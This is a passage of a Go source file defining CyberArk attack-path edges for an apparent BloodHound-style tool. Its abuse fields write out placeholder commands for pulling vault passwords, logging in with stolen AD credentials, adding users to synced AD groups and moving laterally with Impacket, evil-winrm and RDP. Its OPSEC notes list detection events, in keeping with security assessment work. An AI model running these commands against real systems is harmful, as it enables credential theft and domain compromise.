			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/sdk/get-activities.htm",
		},
	},

	"CyberArk_LinkedTo": {
		Description: "The source account has a credential dependency on the target account. " +
			"The linkType property specifies the relationship type: " +
			"'logon' (ExtraPass1) means the target account provides the credentials CyberArk uses to connect to the source account's target system (the logon account is used to authenticate to the machine where the source account lives); " +
			"'reconcile' (ExtraPass3) means the target account is used to reset the source account's password when rotation fails; " +
			"any other value is a platform-defined additional account (ExtraPass2, ExtraPass4, …) whose real type name comes from the platform's linkedAccounts metadata — for example a Unix 'JumpAccount' or a Cisco 'EnablePassword' used to elevate during password rotation. " +
			"The raw slot is preserved in the extraPassID property and the platform's display name in linkTypeDisplayName. " +
			"Compromising a logon account gives implicit access to all accounts that depend on it, since CyberArk uses the logon account to manage those accounts on the target system, and a reconcile account can reset the password of every account that names it. " +
			"That attack runs from the target of this edge back to its source, against the edge direction. Holding the source account's password does not reveal the linked account, so the edge is non-traversable: BloodHound pathfinding would otherwise report false paths such as \"access to any account leads to its Domain Admin reconcile account\". " +
			"To find a linked account's real blast radius, anchor the query on the linked account, for example `MATCH p=(dependent:CyberArk_Account)-[:CyberArk_LinkedTo]->(linked:CyberArk_Account {name: '<name>'}) RETURN p`.",
		WindowsAbuse: "For linkType=logon — the logon account's password is used by CyberArk to connect to the target system. " +
			"Retrieving the logon account's password gives credentials valid on the target system, " +
			"and since the logon account authenticates to manage all dependent accounts, its credentials provide access to the same systems:\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"# Retrieve the logon account password (the target of this edge)\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts/<logonAccountId>/Password/Retrieve\" `\n" +
			"    -Method POST -Headers $headers -Body '{}' -ContentType 'application/json'\n\n" +
			"# Use those credentials for lateral movement to the target system\n" +
			"$cred = New-Object System.Management.Automation.PSCredential('<user>', (ConvertTo-SecureString '<retrieved-pass>' -AsPlainText -Force))\n" +
			"Invoke-Command -ComputerName <targetSystem> -Credential $cred -ScriptBlock {whoami}",
		LinuxAbuse: "For linkType=logon — retrieve the logon account credentials and use for lateral movement:\n\n" +
			"# Retrieve the logon account password\n" +
			"LOGON_PASS=$(curl -s -X POST \"https://<pvwa>/PasswordVault/API/Accounts/<logonAccountId>/Password/Retrieve\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\" \\\n" +
			"  -H \"Content-Type: application/json\" \\\n" +
			"  -d '{}' | tr -d '\"')\n\n" +
			"# Use with Impacket or SSH for lateral movement\n" +
			"impacket-psexec '<user>:<password>@<targetSystem>'\n" +
			"ssh <user>@<targetSystem>",
		OpsecNotes: "Logon account chains are frequently overlooked in privilege analysis because they are not obvious from safe membership alone. " +
			"The logon account for many privileged accounts is itself a highly privileged service account managed by CyberArk. " +
			"Retrieving a logon account's password is logged in the audit trail; however, the cascading effect on all dependent accounts is not immediately apparent. " +
			"Monitor for unusual access to logon and reconcile accounts — these are typically only accessed by the CPM service, not by human operators.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/configuring-accounts.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/defining-logon-account.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/defining-reconcile-account.htm",
		},
	},
	"CyberArk_UsesPSMServer": {
		Description: "The source platform routes all privileged session connections through the target PSM (Privileged Session Manager) server. " +
			"Every account using this platform has its sessions isolated, brokered, and recorded by this PSM server. " +
			"The PSM server acts as a proxy between the requesting user and the target system — users connect to the PSM server, which then connects to the target using the managed credential.",
		WindowsAbuse: "Compromising the PSM server exposes all sessions it processes — including live in-flight sessions and stored session recordings. " +
			"The PSM server runs on Windows Server with CyberArk PSM components:\n\n" +
			"# PSM stores session recordings locally before transferring to the Session Recording vault\n" +
			"# Default recording path: C:\\ProgramData\\CyberArk\\PSM\\Sessions\\\n" +
			"# Recordings are in CyberArk proprietary format — playable via PVWA Recordings viewer\n" +
			"# PSM server also caches connection parameters that may contain target system details\n" +
			"# Lateral movement to PSM server may be possible via its Windows Attack Surface (RDP, WinRM, etc.)",
		LinuxAbuse: "PSM for Windows is a Windows-only component. PSM for SSH (PSMP) runs on Linux and handles SSH session brokering:\n\n" +
			"# PSMP default installation path\n" +
			"ls /opt/CARKpsmp/\n" +
			"# Session recordings and logs\n" +
			"ls /var/opt/CARKpsmp/logs/\n" +
			"# PSMP configuration\n" +
			"cat /etc/opt/CARKpsmp/basic_psmpserver.conf",
		OpsecNotes: "PSM servers are high-value targets and typically have enhanced security controls and monitoring. " +
			"All privileged sessions passing through PSM are logged with full session metadata. " +
			"The PSM server itself is typically hardened and managed by CyberArk — direct access to PSM servers is usually restricted to infrastructure administrators.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/manage-psm-for-windows.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/psm-manage-recordings.htm",
		},
	},

	"CyberArk_ManagedByPSM": {
		Description: "The source account's privileged sessions are managed and recorded by the target PSM server, inferred from the account's platform PSM configuration. " +
			"This edge directly links a specific account to its session recording infrastructure, identifying which PSM server processes connections to that account's target system.",
		WindowsAbuse: "Compromising the PSM server identified by this edge grants the ability to intercept sessions for this specific account. " +
			"All connections to the target system using this account are proxied through the PSM server:\n\n" +
			"# To initiate a PSM-brokered session to this account's target system:\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"$body = @{Reason = 'authorized'; ConnectionComponent = 'PSM-RDP'} | ConvertTo-Json\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts/<accountId>/PSMConnect\" `\n" +
			"    -Method POST -Headers $headers -Body $body -ContentType 'application/json'",
		LinuxAbuse: "Initiate a PSM-brokered SSH session:\n\n" +
			"curl -s -X POST \"https://<pvwa>/PasswordVault/API/Accounts/<accountId>/PSMConnect\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\" \\\n" +
			"  -H \"Content-Type: application/json\" \\\n" +
			"  -d '{\"Reason\":\"authorized\",\"ConnectionComponent\":\"PSM-SSH\"}'",
		OpsecNotes: "All PSM-brokered sessions are logged with full session metadata and content recording. " +
			"The end user never receives the plaintext credential — authentication to the target system is performed internally by PSM. " +
			"Session recordings are stored in the CyberArk Session Recording vault and can be reviewed by administrators.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/manage-psm-for-windows.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/sdk/psm-connect.htm",
		},
	},

	"CyberArk_HasConnectionComponent": {
		Description: "The source platform has the target connection component enabled, defining the session protocols available for accounts on this platform. " +
			"Common connection components include PSM-RDP (Remote Desktop), PSM-SSH (Secure Shell), PSM-Telnet, PSM-WebApp, and custom components. " +
			"The enabled property indicates if the component is currently active. " +
			"This determines which protocols an attacker can use when initiating PSM-brokered sessions through CyberArk_HasAccessTo edges.",
		WindowsAbuse: "RDP connection components (e.g. PSM-RDP, PSM-RDP-LCL) enable interactive desktop sessions to Windows target systems without exposing the plaintext password:\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"# Initiate RDP session via PSM (requires useAccounts permission on the account)\n" +
			"$body = @{Reason = 'authorized'; ConnectionComponent = 'PSM-RDP'} | ConvertTo-Json\n" +
			"$rdpFile = Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts/<accountId>/PSMConnect\" `\n" +
			"    -Method POST -Headers $headers -Body $body -ContentType 'application/json'\n" +
			"# The response contains an RDP file or redirect URL to launch the session",
		LinuxAbuse: "SSH connection components enable shell access to Unix/Linux targets through PSM for SSH (PSMP):\n\n" +
			"# Initiate SSH session via PSMP using the PSM-SSH connection component\n" +
			"# Syntax: ssh <user>@<pvwa-or-psmp-host> -p <port>\n" +
			"# PSMP intercepts the connection and authenticates to the target using the vault credential\n\n" +
			"# Or via REST API:\n" +
			"curl -s -X POST \"https://<pvwa>/PasswordVault/API/Accounts/<accountId>/PSMConnect\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\" \\\n" +
			"  -H \"Content-Type: application/json\" \\\n" +
			"  -d '{\"Reason\":\"authorized\",\"ConnectionComponent\":\"PSM-SSH\"}'",
		OpsecNotes: "All connection component sessions are fully logged and recorded by PSM. " +
			"Session recordings include keystroke logging and screen capture depending on platform configuration. " +
			"The type of connection component reveals target system types: RDP implies Windows systems, SSH implies Unix/Linux or network devices.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/cc-about-connection-components.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/sdk/psm-connect.htm",
		},
	},
	"CyberArk_SyncsToUser": {
		Description: "The source Active Directory user is synchronized to the target CyberArk Vault user via LDAP directory integration. " +
			"The AD user's identity and credentials are mapped directly to the CyberArk user — if LDAP authentication is configured on the PVWA, " +
			"the AD user's password (or Kerberos ticket) authenticates them to CyberArk without a separate Vault password. " +
			"This edge bridges the AD and CyberArk attack surfaces: compromising the AD user grants full access to all CyberArk safes and accounts the Vault user is a member of.",
		WindowsAbuse: "After compromising the AD user account (via Kerberoasting, AS-REP roasting, credential theft, pass-the-hash, etc.), " +
			"authenticate to CyberArk PVWA using LDAP authentication:\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"# Authenticate using compromised AD credentials (LDAP auth method)\n" +
			"$body = @{username = 'DOMAIN\\<user>'; password = '<compromised-password>'} | ConvertTo-Json\n" +
			"$token = Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Auth/LDAP/Logon\" `\n" +
			"    -Method POST -Body $body -ContentType 'application/json'\n\n" +
			"# Now use $token to access all CyberArk resources of the synced Vault user\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"# List accessible safes\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Safes\" -Headers $headers\n" +
			"# Retrieve credentials from accessible accounts\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts/<accountId>/Password/Retrieve\" `\n" +
			"    -Method POST -Headers $headers -Body '{}' -ContentType 'application/json'",
		LinuxAbuse: "Authenticate to PVWA using compromised AD credentials via LDAP auth:\n\n" +
			"TOKEN=$(curl -s -X POST \"https://<pvwa>/PasswordVault/API/Auth/LDAP/Logon\" \\\n" +
			"  -H \"Content-Type: application/json\" \\\n" +
			"  -d '{\"username\":\"DOMAIN\\\\<user>\",\"password\":\"<compromised-password>\"}' | tr -d '\"')\n\n" +
			"# List accessible safes\n" +
			"curl -s \"https://<pvwa>/PasswordVault/API/Safes\" -H \"Authorization: Bearer $TOKEN\"\n\n" +
			"# Retrieve credentials from accessible accounts\n" +
			"curl -s -X POST \"https://<pvwa>/PasswordVault/API/Accounts/<accountId>/Password/Retrieve\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\" \\\n" +
			"  -H \"Content-Type: application/json\" -d '{}'",
		OpsecNotes: "LDAP-based authentication to CyberArk PVWA generates login events in both Active Directory " +
			"(Kerberos TGT/TGS requests or NTLM authentication — Event IDs 4768, 4769, 4776) and in the CyberArk Vault audit trail (login event under the Vault username). " +
			"Failed authentication attempts may trigger AD account lockout if threshold policies are configured. " +
			"The CyberArk PVWA web application firewall may also log and alert on unusual authentication patterns.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/ldap-integration.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/configuring-ldap-authentication.htm",
		},
	},

	"CyberArk_SyncsToGroup": {
		Description: "The source Active Directory group is synchronized to the target CyberArk Vault group via LDAP directory integration. " +
			"AD group membership changes automatically propagate to CyberArk group membership after each LDAP sync cycle, " +
			"meaning that adding an account to the AD group grants it all CyberArk safe permissions assigned to the corresponding Vault group — " +
			"without making any direct changes inside CyberArk. This is a stealthy privilege escalation path through AD group manipulation.",
		WindowsAbuse: "Add a compromised or controlled AD user to the synchronized AD group to inherit the CyberArk group's safe permissions:\n\n" +
			"# Add user to the AD group (requires AD permissions to modify the group)\n" +
			"Add-ADGroupMember -Identity '<AD-Group-Name>' -Members '<compromised-user>'\n\n" +
			"# After the next CyberArk LDAP sync, the user will have all safe permissions of the CyberArk group\n" +
			"# LDAP sync interval is configurable — check CyberArk LDAP integration settings\n" +
			"# Force sync (if you have PVWA admin access):\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $adminToken\"}\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/WebServices/PIMServices.svc/Users/SyncFromDirectory\" `\n" +
			"    -Method POST -Headers $headers",
		LinuxAbuse: "Add a user to the AD group via LDAP modification or Samba tools:\n\n" +
			"# Using net rpc (requires credentials for a group admin)\n" +
			"net rpc group addmem '<AD-Group-Name>' '<compromised-user>' -U '<admin-user>' -S '<dc-host>'\n\n" +
			"# Using ldapmodify\n" +
			"ldapmodify -x -H ldap://<dc-host> -D 'CN=admin,DC=domain,DC=com' -w '<password>' << EOF\n" +
			"dn: CN=<AD-Group-Name>,OU=Groups,DC=domain,DC=com\n" +
			"changetype: modify\n" +
			"add: member\n" +
			"member: CN=<compromised-user>,OU=Users,DC=domain,DC=com\n" +
			"EOF",
		OpsecNotes: "AD group membership changes are logged in Active Directory security events: " +
			"Event ID 4728 (member added to global security group), 4732 (member added to local security group), or 4756 (member added to universal security group). " +
			"CyberArk LDAP sync has a configurable interval (often 5–60 minutes) — the privilege change may not take effect immediately in CyberArk. " +
			"The corresponding CyberArk permission change may not generate a Vault audit event until the sync occurs, " +
			"creating a window where the AD change exists but CyberArk access has not yet been updated.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/ldap-integration.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/configuring-directory-mappings.htm",
		},
	},
	"CyberArk_SyncsToADUser": {
		Description: "The source CyberArk account stores credentials for the target Active Directory user account. " +
			"This relationship is inferred: the account's address is one of the target domains, and its user name — reduced to the bare account name if stored as DOMAIN\\user or user@domain — gives the AD user USER@DOMAIN. " +
			"Retrieving this credential from CyberArk yields the plaintext password for the AD user, enabling direct AD authentication and lateral movement across the domain. " +
			"This is a cross-domain bridge edge from the CyberArk attack surface into Active Directory.",
		WindowsAbuse: "Retrieve the AD user's plaintext password from CyberArk, then use it for AD lateral movement:\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"# Retrieve the credential (requires retrieveAccounts permission on the safe)\n" +
			"$password = Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts/<accountId>/Password/Retrieve\" `\n" +
			"    -Method POST -Headers $headers -Body '{}' -ContentType 'application/json'\n\n" +
			"# Use retrieved credentials for AD authentication\n" +
			"$secPass = ConvertTo-SecureString $password -AsPlainText -Force\n" +
			"$cred = New-Object System.Management.Automation.PSCredential('<domain>\\<adUser>', $secPass)\n\n" +
			"# Lateral movement options:\n" +
			"Invoke-Command -ComputerName <target> -Credential $cred -ScriptBlock {whoami; hostname}\n" +
			"Enter-PSSession -ComputerName <target> -Credential $cred\n" +
			"# Or use with PsExec, WMI, RDP, etc.",
		LinuxAbuse: "Retrieve the credential and use for AD lateral movement with Linux tools:\n\n" +
			"# Retrieve credential from CyberArk\n" +
			"PASSWORD=$(curl -s -X POST \"https://<pvwa>/PasswordVault/API/Accounts/<accountId>/Password/Retrieve\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\" \\\n" +
			"  -H \"Content-Type: application/json\" \\\n" +
			"  -d '{}' | tr -d '\"')\n\n" +
			"# Kerberos authentication\n" +
			"echo \"$PASSWORD\" | kinit <adUser>@<DOMAIN.COM>\n\n" +
			"# SMB / lateral movement with Impacket\n" +
			"impacket-psexec '<domain>/<adUser>:<password>@<target>'\n" +
			"impacket-wmiexec '<domain>/<adUser>:<password>@<target>'\n\n" +
			"# WinRM\n" +
			"evil-winrm -i <target> -u <adUser> -p \"$PASSWORD\" -d <domain>",
		OpsecNotes: "Password retrieval from CyberArk is logged in the Vault audit trail under the requesting user's identity. " +
			"Subsequent use of the retrieved credential in Active Directory generates standard Windows authentication events: " +
			"Event ID 4624 (successful logon), 4625 (failed logon), 4768/4769 (Kerberos TGT/TGS requests), or 4776 (NTLM authentication). " +
			"Unusual authentication from unexpected source IPs or outside normal business hours — correlated with a prior CyberArk retrieval event — may indicate credential exfiltration.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/sdk/getaccountpasswordvalue.htm",
			"https://attack.mitre.org/techniques/T1555/",
		},
	},

	"CyberArk_CanConnect": {
		Description: "The source CyberArk account stores credentials valid for authenticating to the target Active Directory computer. " +
			"This relationship is inferred: the account's address is the fully qualified name of a host inside one of the target domains, matched to the computer of that name (IP addresses and short host names are not matched). " +
			"The localUser property holds the account's name on that machine: the account stores a local (non-domain) credential for it, potentially including local administrator access. " +
			"Retrieving this credential enables direct lateral movement to the target computer.",
		WindowsAbuse: "Retrieve the local or machine account credential from CyberArk, then connect to the target computer:\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"# Retrieve the credential\n" +
			"$password = Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts/<accountId>/Password/Retrieve\" `\n" +
			"    -Method POST -Headers $headers -Body '{}' -ContentType 'application/json'\n\n" +
			"$secPass = ConvertTo-SecureString $password -AsPlainText -Force\n" +
			"# For local account (localUser=true), prefix username with the machine name or '.'\n" +
			"$cred = New-Object System.Management.Automation.PSCredential('.\\<localUser>', $secPass)\n\n" +
			"# Connect to target computer\n" +
			"Invoke-Command -ComputerName <targetComputer> -Credential $cred -ScriptBlock {whoami}\n" +
			"# RDP\n" +
			"cmdkey /add:<targetComputer> /user:'.\\<localUser>' /pass:'<password>'\n" +
			"mstsc /v:<targetComputer>",
		LinuxAbuse: "Retrieve the credential and use Impacket or other tools for lateral movement:\n\n" +
			"# Retrieve credential\n" +
			"PASSWORD=$(curl -s -X POST \"https://<pvwa>/PasswordVault/API/Accounts/<accountId>/Password/Retrieve\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\" \\\n" +
			"  -H \"Content-Type: application/json\" \\\n" +
			"  -d '{}' | tr -d '\"')\n\n" +
			"# Impacket lateral movement (local admin account)\n" +
			"impacket-psexec './<localUser>:$PASSWORD@<targetComputer>'\n" +
			"impacket-smbexec './<localUser>:$PASSWORD@<targetComputer>'\n\n" +
			"# WinRM\n" +
			"evil-winrm -i <targetComputer> -u <localUser> -p \"$PASSWORD\"\n\n" +
			"# RDP\n" +
			"xfreerdp /v:<targetComputer> /u:<localUser> /p:\"$PASSWORD\"",
		OpsecNotes: "CyberArk password retrieval is logged in the Vault audit trail. " +
			"Subsequent connection to the target computer generates Windows Security events: Event ID 4624 (logon), 4648 (explicit credential logon). " +
			"Local administrator account usage is particularly visible in endpoint detection and response (EDR) solutions and may trigger privileged account alerts. " +
			"Pass-the-hash using the retrieved credential NTLM hash (if not rotating) may allow authentication without the plaintext password.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/sdk/getaccountpasswordvalue.htm",
			"https://attack.mitre.org/techniques/T1078/003/",
		},
	},
	"CyberArk_InstanceContains": {
		Description: "The source CyberArk instance (PVWA/Vault) contains the target top-level configuration object — a safe, platform, PSM server, or connection component. " +
			"Users and groups are deliberately excluded from this containment edge to avoid a large edge fan-out in LDAP-synced vaults. " +
			"This is structural environment containment used for scoping a graph to a single deployment; it is not an attack path on its own.",
		OpsecNotes: "This relationship is derived from collected structure and generates no audit events by itself. " +
			"Use it to bound queries to one vault before pivoting into the access and escalation edges (CyberArk_HasAccessTo, CyberArk_CanGrantAccessTo, CyberArk_CanRetrieveViaCCP) that do represent real attack paths.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/the-privileged-access-security-solution.htm",
		},
	},
	"CyberArk_PSMServerHostedOn": {
		Description: "The source CyberArk PSM server runs on the target Active Directory computer, inferred by matching the PSM server's configured address to the computer of that name (an IP address will not match). " +
			"This cross-domain correlation edge bridges CyberArk session infrastructure to its underlying host, so the computer's Active Directory attack surface and the PSM server's session exposure can be reasoned about together.",
		WindowsAbuse: "Compromising the underlying computer is equivalent to compromising the PSM server it hosts: every session the PSM brokers, and every recording it stages locally, becomes reachable.\n\n" +
			"# From the host, PSM for Windows stages recordings before transfer:\n" +
			"# C:\\ProgramData\\CyberArk\\PSM\\Sessions\\\n" +
			"# Pivot to the host via its normal Windows attack surface (RDP, WinRM, SMB),\n" +
			"# then follow this PSM server's CyberArk_ManagedByPSM / CyberArk_UsesPSMServer edges\n" +
			"# to see exactly which accounts and platforms route their sessions through it.",
		LinuxAbuse: "For PSM for SSH (PSMP) the host is Linux; landing on it exposes the SSH session broker and its logs:\n\n" +
			"ls /opt/CARKpsmp/\n" +
			"ls /var/opt/CARKpsmp/logs/\n" +
			"cat /etc/opt/CARKpsmp/basic_psmpserver.conf",
		OpsecNotes: "PSM hosts are high-value and typically hardened and heavily monitored; interactive access to them is conspicuous. " +
			"The correlation is inferred by name/address match and may be approximate — verify the mapping before relying on it. All sessions brokered by the PSM remain fully logged and recorded regardless of host access.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/manage-psm-for-windows.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/the-psm-for-ssh.htm",
		},
	},
}
